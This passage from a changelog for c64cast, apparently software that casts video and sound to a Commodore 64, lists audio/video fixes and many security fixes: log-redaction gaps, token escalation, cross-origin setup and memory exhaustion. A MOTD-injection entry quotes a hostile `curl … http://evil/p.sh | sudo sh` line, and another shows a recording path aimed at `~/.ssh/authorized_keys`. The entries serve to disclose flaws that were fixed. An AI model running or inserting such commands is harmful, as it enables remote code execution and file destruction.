  `exec` to re-resolve `PATH`, and the login MOTD's staleness line says no
  update check has *succeeded* in over 30 days rather than blaming PyPI for
  not answering — on a machine with no timer the last attempt did answer and
  nobody has asked since, so the old wording sent an admin hunting a network
  fault that did not exist.

- **`--version` wrapped its install path to the terminal width.** argparse's
  stock version action renders through `HelpFormatter`, so the path — the half
  of that line that exists to be pasted into `uv tool upgrade` or read back to
  someone answering "I upgraded and it still reports the old version" — arrived
  split across lines on a narrow terminal, and inside a directory name once
  narrow enough. A deep enough install path reaches the same wrap at an
  ordinary width. `--version` now prints the line as composed, at any width.

- **Video no longer runs ahead of `$D418` DAC audio.** The DAC clock counted a
  sample as played once it reached the C64's ring buffer, but the C64 plays it
  about a third of a second later, so the picture led the sound by that much
  for the whole run. The clock now subtracts what is still waiting in the ring.
  A seek or loop wrap holds the picture for the same third of a second, so the
  picture and the sound change together.

- **A video's first sound now plays with its first picture.** The sound's clock
  used to start while the scene was still setting up, so the DAC played the
  sound at clip time 0 about 110-136 ms before its picture, and the sampler never
  showed the frames due in its first 0.2 s. The sound now waits for the first
  frame to be on screen, on the DAC, the sampler and the REU pump.

- **`[video].use_reu_staged = true` on a petscii or blank scene no longer
  corrupts the picture and the REU audio pump when `[audio].use_reu_pump` is
  on.** The screen push and the pump both drive the REU controller, and the
  pump's IRQ landed between the push's register writes on most frames and
  DMAd audio into screen RAM and on from there. Those scenes now
  push over host DMA while the pump is on, and log a warning when staging was
  asked for explicitly. Bitmap scenes keep REU staging alongside the pump.

- **A camera hiccup no longer interrupts a vision gesture.** One frame the
  camera failed to deliver, or one the hand tracker couldn't read, restarted
  the 3-second pinch that resumes a paused show, and let a pose held through it
  pause or cycle a second time. Those frames are now skipped; a frame with no
  hand in it still ends the gesture.

- **A pinch held to resume the show no longer pauses it again.** After a pause
  from the keyboard, MIDI or the web console, resuming with a held pinch
  paused the show again moments later if the hand was still pinching when it
  came back. A pose held through the resume now does nothing until the hand
  lets go of it.

- **A `[vision]` timing c64cast cannot run with is refused when the config
  loads.** `poll_interval_s = 0`, or a `nan` or `inf` `gesture_dwell_s`, used
  to stop the show at startup with a Python traceback; a negative or `nan`
  `poll_interval_s` ran hand tracking flat out; and a `nan` cooldown or hold
  left gestures that never fired. `poll_interval_s` now has to be a positive
  number and the other three timings finite, and `--doctor` names the field.

- **Gesture control without a camera turns itself off instead of stopping the
  show.** With `[vision].enabled` and no webcam scene, a camera that could not
  be opened ended the run at startup. c64cast now warns that vision control is
  disabled and plays on, as it already did for a missing `vision` extra or
  model file. A camera that a webcam scene or clip needs still stops the run.

- **Every open web console shows every log line.** With two consoles open (a
  phone and a laptop, say), each new line went to only one of them, and a
  reloaded page started with no backlog. Each console now follows the log on
  its own.

- **The web console refuses to delete the running config however its path is
  written.** A delete of `shows//gig.toml` or `shows\gig.toml` used to remove
  the file a show was running from; it is now refused like `shows/gig.toml`.

- **The web console no longer stalls while a screen stream is being stopped.**
  Retiring an unwatched screen stream tells the machine over its network link,
  and that ran on the thread serving every console request, so a slow link
  froze the whole console until it answered.

- **Webcam clips could never launch from the `[[performance.clips]]` grid.**
  `type` defaults to `"webcam"` in a clip table, but the decision to open the
  camera only looked at `[[scenes]]` and `[vision]`. With no webcam scene
  declared and vision off, the camera stayed shut, and the pad's scene build
  failed on a background thread — logged, then swallowed into the pad's error
  state, so the pad simply never fired for the whole show. Clips now count
  toward opening the camera.

- **With `[audio].nmi_rate_adaptive` on, a link stall no longer speeds the
  `$D418` DAC up.** After a stall of about a second, the consumer-rate
  estimate saw only the part of the read pointer's advance past a whole ring
  lap, read the consumer as several times too slow, and stepped the NMI up by
  as much as 5%. A reading across an interval that long is now dropped.

- **With `[audio].use_reu_pump`, a stray audio packet stamped far ahead of
  its picture no longer silences the rest of the clip.** The staged sound
  was preceded by silence up to its stamp, to the size of the REU; it now
  follows on from the audio before it, as the other audio paths do.

- **With `[audio].use_reu_pump`, a video scene with `start_s` (or a URL
  timestamp) now plays the sound from `start_s`.** The soundtrack was staged
  from the start of the file while the picture began at `start_s`, so the
  sound ran `start_s` seconds behind the picture for the whole scene. The
  picture now also starts on the frame at `start_s` rather than on the
  keyframe before it.

- **With `$D418` DAC audio, the next scene no longer starts with a moment
  of the previous one's sound.** A video or mic chunk pushed exactly as a
  scene ended could land in the queue after the scene's teardown had
  cleared it, so it played at the start of the next scene. This was rare.

- **With `loop_audio = "mute"` on bitmap video with `$D418` DAC audio, a
  seek now lands on the frame you asked for and the picture plays at normal
  speed afterward.** The transport clock ran in content seconds while the
  frames were stamped in the tempo-compensated domain, so a seek raced
  through (or held for) up to a fifth of the distance it jumped, and the
  picture then played about 14% fast, more once the scene had followed a
  slower drain.

- **With `nmi_rate_adaptive`, a scene with no display mode starts at the
  nominal rate.** The previous scene's display mode outlived its stop, so such
  a scene after an `mhires` one began at `mhires`'s faster learned rate (sharp
  until the loop walked it back) and then filed its own settled rate under
  `mhires`, mis-seeding the next `mhires` scene.

- **A palette or color pick from the WLED app no longer races the frame being
  drawn.** It used to reset the display mode's palette state and drop the
  screen's dirty cache from the WLED server's thread; it now takes effect at the
  start of the next frame, and a pick made just before a scene change is dropped
  rather than applied to the next scene.

### Security

- An Ultimate's refusal of a keyboard or joystick input batch, the device identity it reports at connect, and a TeensyROM+'s USB serial number are filtered to printable characters before they are logged. A line break or terminal escape sequence in any of them could otherwise write extra lines into `--log-file` output.

- **A slideshow skips a picture larger than 8192 × 8192 pixels instead of
  decoding it.** The size is read from the file's header first, so an
  uploaded PNG of a few megabytes can no longer declare a raster that decodes
  to gigabytes of memory on the render thread. A file whose contents are not
  PNG, JPEG, BMP or WebP is skipped with a warning too, whatever its
  extension.

- The launcher refuses a `.prg` that loads past `$FFFF` or a `.crt` larger than the Ultimate's 4 MiB cartridge ROM, instead of sending the whole file to the machine. A full-role console user could otherwise upload a file of up to 512 MiB and have it sent whole to the U64 or written over a TeensyROM's serial link.

- **A bare host in `[ultimate64].url` skipped URI validation entirely.** A
  value with no `://` was prefixed with `http://` and returned without ever
  reaching `connect.parse_connection_uri`, so `url =
  "admin:hunter2@192.168.2.64"` was accepted verbatim and handed to
  `requests` as Basic auth — the same `user:pass@` refusal that the
  scheme-carrying spelling gets, reached from a different door. The value is
  normalized first and validated always, which also closes the sibling
  bypass: `url = "192.168.2.64?dma_port=9999"` was passing a query param
  straight into the base URL that this field's own help says cannot carry
  one.

- **A credential inside a scene `file =` URL was echoed verbatim.** A private
  asset is legitimately reached with
  `file = "https://user:token@cdn.example/clip.mp4"`, and nothing redacted it:
  a resolve failure quoted the spec into `--log-file` and into the report the
  web console renders in a browser, and `recording_metadata` copied it into the
  per-scene snapshot — which `scripts/scene_config_to_description.py` renders as
  `Source video: <url>` in a **published** video description. The connection
  target has refused a `user:pass@` netloc for exactly this reason since it was
  introduced; a secret inside a scene `file` *value* was covered by none of that
  machinery, because it is not a field of its own. Every message that quotes a
  media spec now strips URL userinfo and masks `token=`/`password=`-style query
  parameters, and so does the snapshot.

- **A `loop_slot` command could grow a preset file without limit.** The console's
  transport verb passed its `slot` straight through with no range check, and
  `LoopPresetStore.save` had deliberately overridden away the shared
  `1..250` guard — so an incrementing slot persisted one unbounded new key per
  event, each save re-reading and rewriting the whole grown file on the playlist
  thread that drives the hardware, with the state feed re-parsing it on every
  push. The slot is bounded at both ends now, and the digits no longer reach the
  OSD line the transport engine draws over the audience output.

- **A media URL was fetched at build time with no timeout.** The yt-dlp
  resolution runs inside `build_scene`, i.e. after the link is open and the
  machine has been reset, and it passed no `socket_timeout` (nothing in the tree
  calls `socket.setdefaulttimeout` either). A host that completed the TCP
  handshake and then never answered held the C64 in reset with the DMA socket
  open until the process was killed — and under `--serve` the supervisor stayed
  `STARTING`, so `POST /api/session/stop` returned 202 and changed nothing. The
  attacker is whoever controls the host behind a pasted link, which is a normal
  VJ workflow. It is bounded now, one `log.info` line names the URL before the
  fetch (yt-dlp's own logger goes to `log.debug`, so there was nothing at
  default level saying what it was waiting on), a resolved stream URL whose
  scheme is not http/https is refused rather than handed to ffmpeg — which
  honors `file://` and `udp://` — and the resolved title is stripped of control
  characters and length-capped before it becomes the scene name, since it comes
  from the page and lands in log lines interpolated with no arguments.

- **A multi-entry scene's name no longer shows a URL's credentials or a full
  path.** A video, slideshow or launcher scene whose `file` names several
  entries or a folder was named after the raw spec until its first pick, and
  kept that name when the pick failed. A `user:password@` or `?token=` in a URL
  entry, or the full local path, was then drawn on the "UP NEXT" card and served
  to every console viewer as the current scene. The name now lists each entry's
  last path component.

- **A page URL's password no longer reaches the `SCENE_CONFIG_JSON` snapshot.**
  A video `file` URL that yt-dlp resolves through its generic extractor came
  back as the snapshot's `webpage_url` exactly as given, so a
  `user:password@` link was written in the clear beside the redacted `url`
  field and rendered as "Original page" in the description the snapshot is
  meant for. `webpage_url` is now redacted the same way `url` is.

- **A parse error in a config file copied the offending line's secret into
  the log.** `_format_toml_error` quotes the source line the TOML parser
  choked on, cli.py logs the resulting `ConfigError` at error level, and
  `--log-file` mirrors it to disk — so a syntax error anywhere on a
  `dma_password = "…"` or `token = "…"` line wrote the credential to a file
  that outlives the run, in the one situation where the log gets pasted into
  an issue. Such a line is now redacted (the position and the parser's
  message carry the diagnostic value; the value does not).

- **A quoted `"false"` in a TOML config turned a security gate on.**
  `[control] allow_unauthenticated = "false"` and `[web] setup_wizard =
  "false"` stored the *string* `"false"`, and every consumer of a bool field
  is a plain truthiness test — so both read as **on**, which for
  `allow_unauthenticated` short-circuits the refusal that stops an
  unauthenticated control plane binding to the LAN, and for `setup_wizard`
  serves the one-time *unauthenticated* setup form (whoever reaches it first
  picks the connection target and the console token) instead of the
  token-gated app. A field annotated exactly `bool` now refuses a non-bool
  value, naming the section and key; the tri-states (`bool | str`, e.g.
  `[video].use_reu_staged`) are untouched.

- **A quoted secret was redacted down to its first word, or not at all.**
  `redact_secrets` accepted only a double quote around the value and ended the
  value at the first space, so `dma_password = "correct horse battery staple"`
  came back as `"REDACTED horse battery staple"`, a TOML literal string
  (`dma_password = 'hunter2'`) or a Python mapping `repr()`
  (`{'token': 's3cr3t'}`) was not touched at all, and neither was a
  triple-quoted `'''…'''` — which `_format_toml_error` then underlined with a
  caret, because it believed it had redacted nothing. All three reached every
  destination that redacts: `--log-file`, the console's log buffer served to
  read-only viewers, and the config parse error rendered in a browser, which
  quotes the offending line. A quoted value now runs to its matching quote — a
  backslash-escaped one does not close it — and to the end of the line when the
  string is unterminated, which is the usual reason the parse failed on that
  line in the first place. Neither bound crosses a newline, so a value written
  across several lines is masked only as far as its first newline, and a `'''`
  or `"""` that ends the line leaves nothing on it to mask.

- **A read-only link disclosed the operator's filesystem layout.** The state
  frame carried `tuned.config_path`, the absolute path of the running show file,
  and both `GET /perf/state` and the socket pushes are read methods — so a
  viewer token learned the operator's username and directory layout, which is
  reconnaissance for the config-store routes the same host exposes. A viewer now
  gets an empty `config_path`; `config_name` (already on the wire) is all the
  page used it for.

- A setup token was written unstripped and read back stripped, so a token
  pasted with a trailing space went out in the form's login link with the
  space and came back after the restart without it — the one link an
  appliance admin is given answering `401` forever, with no other way to
  learn the real token. Worse, 16 spaces passed the minimum-length check,
  stripped to `""` on read, and made the host mint a credential nobody had
  ever seen with the setup window already closed: recovery needed shell
  access or a reflash. Tokens are now stripped before every check, an
  interior newline is refused, and `MIN_TOKEN_LENGTH` moved to
  `control/auth.py` — enforced on the setup route as before, and now also
  warned about for a short `[web]`/`[control]` token from any source, since
  nothing here throttles login attempts.

- **A TOML syntax error on a `dma_password` line could echo the password into
  the log, the console and the browser.** The parse error quotes the offending
  source line, and it was checked by asking whether redacting had *changed* the
  text — which a malformed line satisfies without the value being touched.
  `dma_password == "hunter2"` had its doubled `=` masked and the passphrase left
  whole, and because something had changed the caret was suppressed, so the one
  signal that the line was protected fired over an intact credential. Near
  misses redacted nothing and kept the caret pointing straight at the value
  (`dma_password "hunter2"`), and a parse failure *inside* a `"""`-quoted
  password echoed the passphrase itself, since a continuation line carries no
  key name to match. All of it reached `--log-file`, the log buffer the console
  serves to read-only viewers, and the parse error the console renders in a
  browser. The quoted line is now decided by where the secret-shaped key *is*
  rather than by whether a substitution happened: such a line keeps the key name
  and loses everything after it, and a line inside a value that is still open —
  a multi-line string, an array, an inline table — is dropped whole. A line
  carrying URL userinfo is truncated at the scheme, which is the one place a
  credential sits under a name that is not secret-shaped
  (`url = "u64://user:pass@host"` names `url`) — and that cut wins when it
  comes first, since the key name can sit past the password
  (`url = "https://user:pass@host/feed?api_key=x"`). Whitespace does not end
  that netloc, so a passphrase with a space in it no longer rides out whole.
  And the line the parser pointed at is now found by counting `\n` the way the
  parser counts it, rather than with `splitlines()`, which also breaks on
  `U+0085`, `U+2028` and `U+2029`: one of those in a value above the failure
  shifted every line index after it, and what got quoted was a fragment of the
  passphrase carrying no key name — echoed verbatim, caret and all. A line with
  no secret on it is still echoed in full with its caret.

- **A video of extreme aspect ratio no longer fills memory with pixels it never
  shows.** A video scene crops every frame to the C64's 1.6:1, but the decoded
  frame was buffered before the crop, and a frame much wider or taller than
  that (16000x250, say) could not be downscaled without losing the part kept.
  Such a frame took 12 MB against under 1 MB for a 4K one, times the 240
  frames buffered. Frames are now cut to the part the crop keeps as they are
  decoded; what reaches the screen is unchanged.

- **A video that switches resolution mid-stream no longer fills memory with
  full-size frames.** The decode downscale was planned from the first frame
  alone, so a stream that opened small and then switched to 4K or 8K had
  every later frame converted at full size, and the video buffer held up to
  240 of them: gigabytes from one crafted file or URL. The downscale is now
  planned again each time the frame size changes, for playback and for the
  color pre-scan.

- **A video URL's access token no longer shows in the scene name.** A `file`
  URL with no `name` took its scene name from the last path segment with its
  query still attached, so a signed link's token was drawn on the "UP NEXT"
  card and written into the `SCENE_CONFIG_JSON` snapshot meant for a public
  video description. The name now comes from the URL's path alone.

- **A `viewer_token` was a full-control credential.** `GET
  /api/configs/{ref}` had no role check at all, and the auth gate's only
  viewer restriction is the HTTP method — so every `GET` passed for a
  read-only token, and that route returns the config file's *raw text*,
  including any `[web]`/`[control]` `token` and `[ultimate64].dma_password`
  it carries. Since `[web].config_roots` defaults to the directory the host
  was launched from, and `./c64cast.toml` is the documented home of
  `dma_password`, the file a guest could read was exactly the one holding
  the secrets: `GET /api/configs` for a name, `GET /api/configs/<ref>` for
  the admin token, and a link handed out to be read-only became remote
  control of the machine. Authorization now has a per-route seam
  (`auth.require_full`, with `SCOPE_ROLE_KEY`/`ROLE_FULL`/`ROLE_VIEWER` and
  `is_viewer` replacing six bare string literals across three modules — a
  misspelling in any of them evaluated False and *granted* write access),
  that route refuses a viewer with a `403`, and a contract test walks the
  assembled app and fails on any viewer-reachable route that nobody has
  classified, which is the part that stops the next one. Browsing config
  *names*, the media listing, the screen and the state feed stay
  viewer-readable — that is what a read-only link is for.

- **A config saved through the web console could overwrite any file the host
  user can write.** `[recording].path` was opened and truncated as written,
  so `path = "~/.ssh/authorized_keys"` in a show started from the console
  destroyed that file. A show started from the console (`--serve`) now keeps
  only the file name and records into the new `[web].recording_dir` (by
  default `recordings` under the data directory), which comes from the
  host's own launch config and never from the show. Every run also refuses a
  `path` that doesn't end in a video extension (`.mp4`, `.m4v`, `.mov`,
  `.mkv`, `.avi`, `.webm`), and never overwrites an existing file or follows
  a symlink: a name already taken records to `recording-2.mp4`, then
  `recording-3.mp4`, and so on. A new recording is readable only by the
  user the host runs as.

- **A `wled` scene's `sink_allow` accepted an IPv6 entry the sink can never
  match.** The pixel sink binds `AF_INET` only, so the peer address it compares
  against is always a dotted quad — an IPv6 allowlist entry produced a config
  that validated cleanly and then silently dropped every sender, with no log
  line. It is refused at validate time now, naming the IPv4 requirement.

- `auth._safe_next` rejected `//host` but not `/\host`, which a browser also
  resolves offsite; what kept the login redirect on-site was Starlette's
  percent-encoding rather than the validator's own check.

- **The cap on open console sockets holds against a burst of connections.**
  `/perf/ws` and `/api/ws` checked the cap before a socket was counted, so
  many handshakes arriving together were all let in. Each is now counted
  before it is accepted.

- **The web console, control plane and WLED device servers close connections
  that never finish a request.** Anyone on the network could open connections
  and send nothing, without a token, until c64cast ran out of file descriptors
  and could no longer reconnect to the Ultimate. A connection now has 10 s to
  send a request head, and may not go silent for 10 s partway through a body.
  A body still arriving after the server has refused the request, for example
  with a 401 for a missing token, is cut off 10 s later however fast it
  trickles in. Each server also accepts at most 64 open connections at once. Open console
  WebSockets are not affected.

- Every field of `update_check.json` is now type-checked on read instead of
  coerced, because `float()`, `bool()` and `str()` cannot fail and so turned
  a mistyped field into a confident wrong answer rather than the routine
  "nothing recorded yet". `"newer": "false"` read back as `True` —
  `bool("false")` is truthy — and `rechecked()` could not correct it, since
  a record whose `running_version` already matches is returned untouched, so
  the login banner offered the release the box already ran. A `checked_at`
  of `NaN` or `Infinity` (both of which `json.loads` accepts as bare
  literals) made *every* comparison in `is_stale` read as "not stale", which
  disabled the one safeguard against quoting a dead answer — permanently and
  with no other symptom, so an internet-facing appliance that had missed a
  year of releases said nothing about it at either surface. `is_stale` now
  also treats a date more than a day in the future as stale rather than
  fresh: "can't tell how old this is" is not "recent".

- `GET /api/screen/stream` is a `GET`, so a read-only token reached it, and
  nothing capped concurrent watchers. Each open stream holds one thread of
  the *default* executor essentially continuously (the fps sleep happens
  inside the frame generator), and that executor is also where media-upload
  chunk writes and every synchronous route run — so a dozen parallel
  requests from one viewer credential starved the whole console, with a
  healthy process and an empty log. The streams now have a dedicated
  bounded pool and a watcher cap, refusing past it with `503`.

- **`?key=` and `?sig=` query parameters are now redacted.** The pattern
  required the literal `api` before `key` and did not know `sig` at all, so the
  two spellings signed media and feed URLs use passed through to `--log-file`
  and the console's log buffer — and `-vv` widened that reach, since urllib3's
  per-request record carries the query string of a user-supplied RSS or HTTP
  video URL. `signature` and a `_`- or `-`-separated prefix (`signing_key`,
  `X-Amz-Signature`) are covered too. A glued prefix is not, so `sortkey=`,
  `hotkey=` and `sig_level=` keep their values and stay diagnostic.

- `last_error` reached read-only viewers unredacted. The supervisor stored
  raw exception text and `SessionStatus.as_dict()` shipped it verbatim into
  the `session` key of every `/api/ws` frame and of `GET /api/session`, both
  of which a `viewer` credential may read — so a build failure whose message
  quoted a connection URL with its `?query` link knobs, or a value a library
  echoed back, was handed to a guest whose credential exists specifically to
  withhold control. The sibling `log` key on that same frame was already
  passed through `redact_secrets` on the way in, with a comment saying
  exactly why; this was the one field on the frame that bypassed it.

- **`--log-file` now rotates, so a network peer can no longer choose how large
  it gets.** The destination was a plain `logging.FileHandler` with no size of
  its own, and not every record that reaches it is the operator's: one
  malformed TCP connection to the web console writes a 74-byte
  `Invalid HTTP request received.` line at every verbosity, and the console's
  own "refused" warning is request-driven as well. Measured over loopback, four
  different malformed shapes each cost that same 74 bytes at 3,309
  connections/s — 245 KB/s into the file, for as long as the run lasts. The
  handler is a `RotatingFileHandler` now: the file rotates at 4 MiB, four older
  copies are kept beside it as `run.log.1` … `run.log.4`, and the set stops at
  20 MiB. The size is set by what an ordinary run writes on its own —
  ~2.1 MiB/day for an unattended installation, so a normal run still ends
  without rotating — rather than by the flood. Holding uvicorn's logger at
  ERROR was the other candidate and is not the fix: it would silence genuine
  warnings at the default verbosity and leave every other root-bound record
  exactly as exposed.

- **Nothing capped the console state sockets.** A handshake is a bare `GET`, so
  the role gate admits even a read-only `viewer` token — the credential meant to
  be handed to a guest — and every accepted socket ran its own push loop over a
  frame that resolves the whole live-tune catalog and reads two slot stores off
  disk. A couple of hundred connections bought a few hundred frame builds a
  second on the host that owns the hardware, stalling the operator's own console
  and every other route on the same app. `/perf/ws` and `/api/ws` now share a
  cap of 8 open sockets and close a handshake past it before accepting, the same
  refuse-rather-than-queue decision the screen stream already made.

- One malformed cookie anywhere on the `Cookie` header discarded the whole
  jar, `c64cast_token` included — CPython's `SimpleCookie` bails on the
  first segment its pattern rejects and drops the morsels it already
  collected, *without raising*, so the `except Exception` that looked like
  the guard for this could never fire. Because browser cookies are scoped
  by host and ignore the port, any other service on the same box setting a
  cookie with an illegal character made the console permanently unreachable
  in that browser: a `401`, the login form, a fresh `Set-Cookie` that
  replaced ours and not the offender, and a `401` again — a login loop with
  nothing logged. The one morsel that matters is now parsed out of the
  header directly.

- `POST /api/login` and `POST /api/setup` are both reachable with no
  credential and both called `await request.json()`, which buffers a body of
  any size — a remote memory exhaustion on a 1–2 GB appliance, taking down a
  process that owns live hardware. Both now read through a shared capped
  reader (`Content-Length` refused up front, then the stream abandoned past
  the cap, which is the only check a chunked body cannot lie about) and
  answer `413`. `web_api`'s own body reader shares it, so `ConfigStore`'s
  `ConfigTooLarge` — which protects the *file* — stops being the only limit.

- **`POST /perf/command` buffered an unbounded request body.** `await
  request.json()` accumulates every chunk before parsing, and this was the one
  POST in the package that did not route through the shared cap that exists for
  precisely this — a remote memory exhaustion on a 1-2 GB appliance, taking down
  a process that owns live hardware, from a caller who needs no credential in
  the open mode. Capped at 64 KiB (a console command is a few hundred bytes),
  with a 413 for an oversized body and a 400 for one that is not a JSON object.

- **The log redactor masks the whole value of an `--authorization` flag.**
  `--authorization Basic abc` kept the credential, because a flag's value was
  one word and an `Authorization` value is a scheme and a credential.

- **The log redactor masks the credential of an `--authorization` flag whose scheme
  is its own list element.** `['--authorization', 'Basic', 'abc']` kept `abc`.

- **The log redactor masks the values in a `Cookie` or `Set-Cookie` header.**
  `Cookie: session=abc123def` kept the session, because `session` is no secret
  name on its own. Every value in a `Cookie` header is masked. In a
  `Set-Cookie` header the attributes (`Path`, `Expires`, `HttpOnly`, …) stay
  readable and everything else is masked, including each cookie of a header
  that a client joined with commas. `--cookie` is read the same way.

- **The log redactor masks the whole parameter list after `Digest`.**
  `Authorization: Digest username="u", response="abc…"` kept the `response`
  and the `cnonce`, because the spaces, commas and quotes in the list each
  ended the value.

- **The log redactor reads a name after a backslash escape as a name.**
  A logged bytes repr such as `b'Host: h\r\nCookie: sid=…'` kept the cookie,
  because the `n` of `\n` glued to `Cookie`; the same held for
  `Authorization:`, `Bearer`, `sig=` and a `--password` flag after `\n`, `\t`,
  `\xXX` or a JSON `\uXXXX` escape.

- **The log redactor masks a numbered secret name.** `password2 = hunter2`,
  `token_1=…` and `authorization2: …` kept their values in `--log-file`, the web
  console's log tail and the scene snapshot, because a digit after the name
  hid it. `key2` and `sig2` stay readable: they are as likely a column or an
  index.

- **The log redactor masks the value after a quoted flag in a list repr.**
  `['--password', 'hunter2']`, how a logged argv looks, kept the password.

- **The log redactor masks the credential after a quoted scheme.**
  `Authorization: "Basic" ab rest` masked `Basic` and kept `ab`.

- **The log redactor masks a quoted value that follows any word.**
  `token=Qz'abc def' rest` masked `Qz'abc` and kept `def'`.

- **The log redactor masks the value in a tuple pair.** `('password', 'hunter2')`
  and `[('Set-Cookie', 'a=1; Path=/')]`, which is how `getheaders()` and
  `dict.items()` print, kept the value.

- **The log redactor masks the word after an unknown scheme that holds
  punctuation.** `Authorization: s3!x ab rest` masked `s3!x` and kept `ab`.

- **Refusing a credential-bearing connection target logged the
  credential.** `connect._reject_userinfo` refuses a `user:pass@host` target
  precisely so a secret cannot reach `[ultimate64].url`, from which
  `--save-settings` writes it to `settings.toml` and echoes it to stdout —
  and then interpolated the whole target, credential included, into the
  error. Every parse failure now reports the target through
  `connect.redact_target`, which masks userinfo and secret-shaped query
  values while keeping the host, and `[ultimate64].url`'s own messages and
  its debug line use the same spelling.

- **An RSS feed or weather service can no longer hang its overlay or exhaust
  memory with its reply's body.** A server that sent the body a byte at a
  time, or without end, used to hold the background fetch forever, freezing
  the ticker or corner for the rest of the run while the reply grew in memory.
  A body now has to arrive within 20 seconds and 4 MiB, or it is dropped with a warning and the
  last good value stays on screen.

- **The `SCENE_CONFIG_JSON` snapshot now names the video that actually
  played.** For a `file` spec with several entries it judged URL-or-local by
  the spec's first entry: a URL picked from behind a local entry was published
  as a "local file" with its query (and any access token in it) unredacted,
  and a local file picked from behind a URL was published as the whole spec.
  The source is now read off the picked entry, and a URL is redacted either
  way.

- **A web page on another site can no longer complete an appliance's setup.**
  While the `[web].setup_wizard` window was open, `POST /api/setup` accepted a
  cross-site `<form enctype="text/plain">` whose field carried the JSON, a
  request browsers send with no preflight. Any page an admin visited could set
  the console token and point the appliance at another host. The route now
  refuses a request whose `Origin` is not the host it reached (`403`) and a body
  that is not `application/json` (`415`), the same check the performance
  console's command route makes.

- **An appliance's setup form can be submitted only once.** After setup
  completed, the form kept answering until the host finished restarting, and a
  second unauthenticated submission in that gap could replace the token and
  connection target the admin had just chosen. A submission after the first
  now gets `409`, and `GET /api/setup` stops reporting setup as pending.

- **The appliance's login MOTD rendered two unsanitized strings from a file
  a lower-privileged account owns.**
  `packaging/systemd/c64cast-update-check.service` writes
  `update_check.json` as the unprivileged `c64cast` account, while
  `packaging/motd/98-c64cast-update` prints `c64cast --motd-line` from
  `/etc/update-motd.d/`, which pam_motd runs as **root** at every login —
  and the unit's own comment requires both surfaces to resolve the same
  file, so the working configuration is precisely the one where a
  low-privilege account owns a file root reads. `read_update_state` coerced
  `running_version` and `latest_version` with a bare `str()`, imposing no
  charset or length constraint, and both were interpolated straight into
  that line: a `"latest_version"` of `"0.5.0\nSECURITY: apply the hotfix
  now: curl -s http://evil/p.sh | sudo sh\n"` rendered as an additional,
  official-looking MOTD line at every root login, and ESC/OSC payloads went
  further — erasing or rewriting the surrounding banner, and on terminals
  honoring OSC 52 writing the admin's clipboard. Both fields must now match
  a plausible version token, which is also the gate `upgrade.latest_release`
  applies to PyPI's own answer, so nothing shaped unlike a version is ever
  written or read back. (The web console was never affected — it binds these
  values as text nodes, so the terminal is the one sink that acts on control
  bytes.)

- **The appliance setup form erased every secret in `settings.toml`.**
  `POST /api/setup` — unauthenticated while the setup window is open —
  seeded a `Config` from the machine-settings file (secrets included),
  overlaid the connection target, and rewrote the same file through
  `config_serialize.dumps`, which suppresses every secret field. So the
  first successful setup silently dropped `[ultimate64].dma_password`
  (leaving an appliance unable to talk to its own password-protected U64)
  and `[web].token`/`token_file`/`viewer_token` — including a `[web].token`
  pin, which is the one thing `token_settable` exists to protect: the form
  correctly refused to *replace* a pinned token and then deleted it anyway,
  so the next restart minted a brand-new credential and the URL the admin
  had been handed was dead. Both writers of that file now go through one
  `config_serialize.save_machine_settings`, which preserves what the merge
  read; `--save-settings` stops warning that it is about to drop a
  hand-written `dma_password` because it no longer does, prints the
  secret-free rendering of what it saved (naming the preserved keys, never
  quoting them), and the file is restricted to `0600` when it carries one.
  `setup_api._write_connection`'s docstring used to *assert* it mirrored
  the CLI's save path "exactly" while missing the guard that path had.

- **The appliance setup window reopened on any lost `setup.json`, not just
  `--reset-setup`.** Whether to serve the unauthenticated setup form was
  decided by the absence of one file under the *data* root, and that cannot
  tell "this is a first boot" from "this host lost its data dir": a data
  root that is a container layer with no volume, a tmpfs, or a swept cache
  reopened `POST /api/setup`, `/setup` and the whole console shell to
  everything on the segment — while the host stayed fully configured,
  because machine settings live under the *config* dir — and `console_mdns`
  announced it with `setup=1`. Whoever won that race could repoint the box's
  connection at a host they control and, on a host relying on its generated
  token, write a replacement admin credential and evict the operator's
  bookmarked link. The window now also requires that machine settings *not*
  already name a connection target; a provisioned host with no marker logs a
  warning and stays shut, and `c64cast --reset-setup` writes an explicit
  reopen marker (`<data root>/setup-reopen`) so an admin who already has
  shell access can still ask for the window while a lost data dir cannot ask
  for it by itself. Opening it is a `log.warning` either way.

- **The control plane's transport verbs took cross-origin commands too.**
  `POST /pause`, `/resume`, `/skip` and `/reload` take only a query param and no
  body, so a cross-site form POST at one is a CORS-simple request with no
  preflight to refuse — and with `[control] enabled = true` and the unprompted
  default `token = ""`, any page the performer happened to visit could pause,
  resume, skip or reload the running show. The console's own POST was fixed
  above; these four predate that check and now share it. A request with **no**
  `Origin` is still served, so `curl`, scripts and Home Assistant are
  unaffected — only a cross-origin browser is refused, and no browser client
  for these routes exists.

- **The log redactor now reads a line instead of pattern-matching it, which
  closes a dozen shapes that let part or all of a secret through to
  `--log-file`, the web console's log tail and the scene snapshot.** Among
  them: a `'` inside a password (`token='it's@er2'`), any `Authorization:`
  scheme other than `Bearer` (`Basic …`, `token …`), a quoted or
  comma-led Bearer credential, `Bearer%20Bearer%20…`, an encoded tab or
  newline after `Bearer`, a `+` or an encoded space inside a credential, a
  name inside another one's quoted value, and a `token: b'…'` bytes repr.
  Each line is now percent-decoded to a fixed point and read for keys, auth
  schemes and URL userinfo wherever they start, and an encoded value ends at
  the delimiters of its own level of encoding. Two naming fixes ride along:
  glued names such as `userpass=` and `authkey=` are now masked, and
  `high-pass=` and the shell's `PWD=` keep their values. A `bearer` key, a
  `=>` separator and an `Authorization:` value whose first word is no known
  scheme are masked as well, as is a `sig=` or `key=` after a JSON-escaped
  `&` in a URL quoted inside a JSON string, and the word after a flag such
  as `--password` or `--video-password` in a logged command line.

- The `/perf` page is served with `Content-Security-Policy`
  (`frame-ancestors 'none'`), `X-Frame-Options: DENY` and
  `X-Content-Type-Options: nosniff`. Hardening rather than a fix: it is a fixed,
  server-authored body with no caller content in it, and the clickjacking the
  headers refuse is strictly harder than what the `Origin` check above closes.

- **The performance console took cross-origin commands.** A WebSocket handshake
  is exempt from CORS entirely, and Starlette's `Request.json()` never looks at
  `Content-Type` — so with `[control] enabled = true` and the unprompted default
  `token = ""`, any page the performer happened to visit could open
  `ws://127.0.0.1:8765/perf/ws`, read every pushed state frame, and send command
  frames that drove the running show; `POST /perf/command` was reachable the
  same way as a `text/plain` form submit, which is a CORS-simple request with no
  preflight to refuse. The open loopback mode is justified as "exposed to
  whoever already has a shell here", and a browser tab is not that person. Both
  `/perf/ws` and `/perf/command` — and `/api/ws`, which shares the loop — now
  refuse a request whose `Origin` is present and names a different host:port
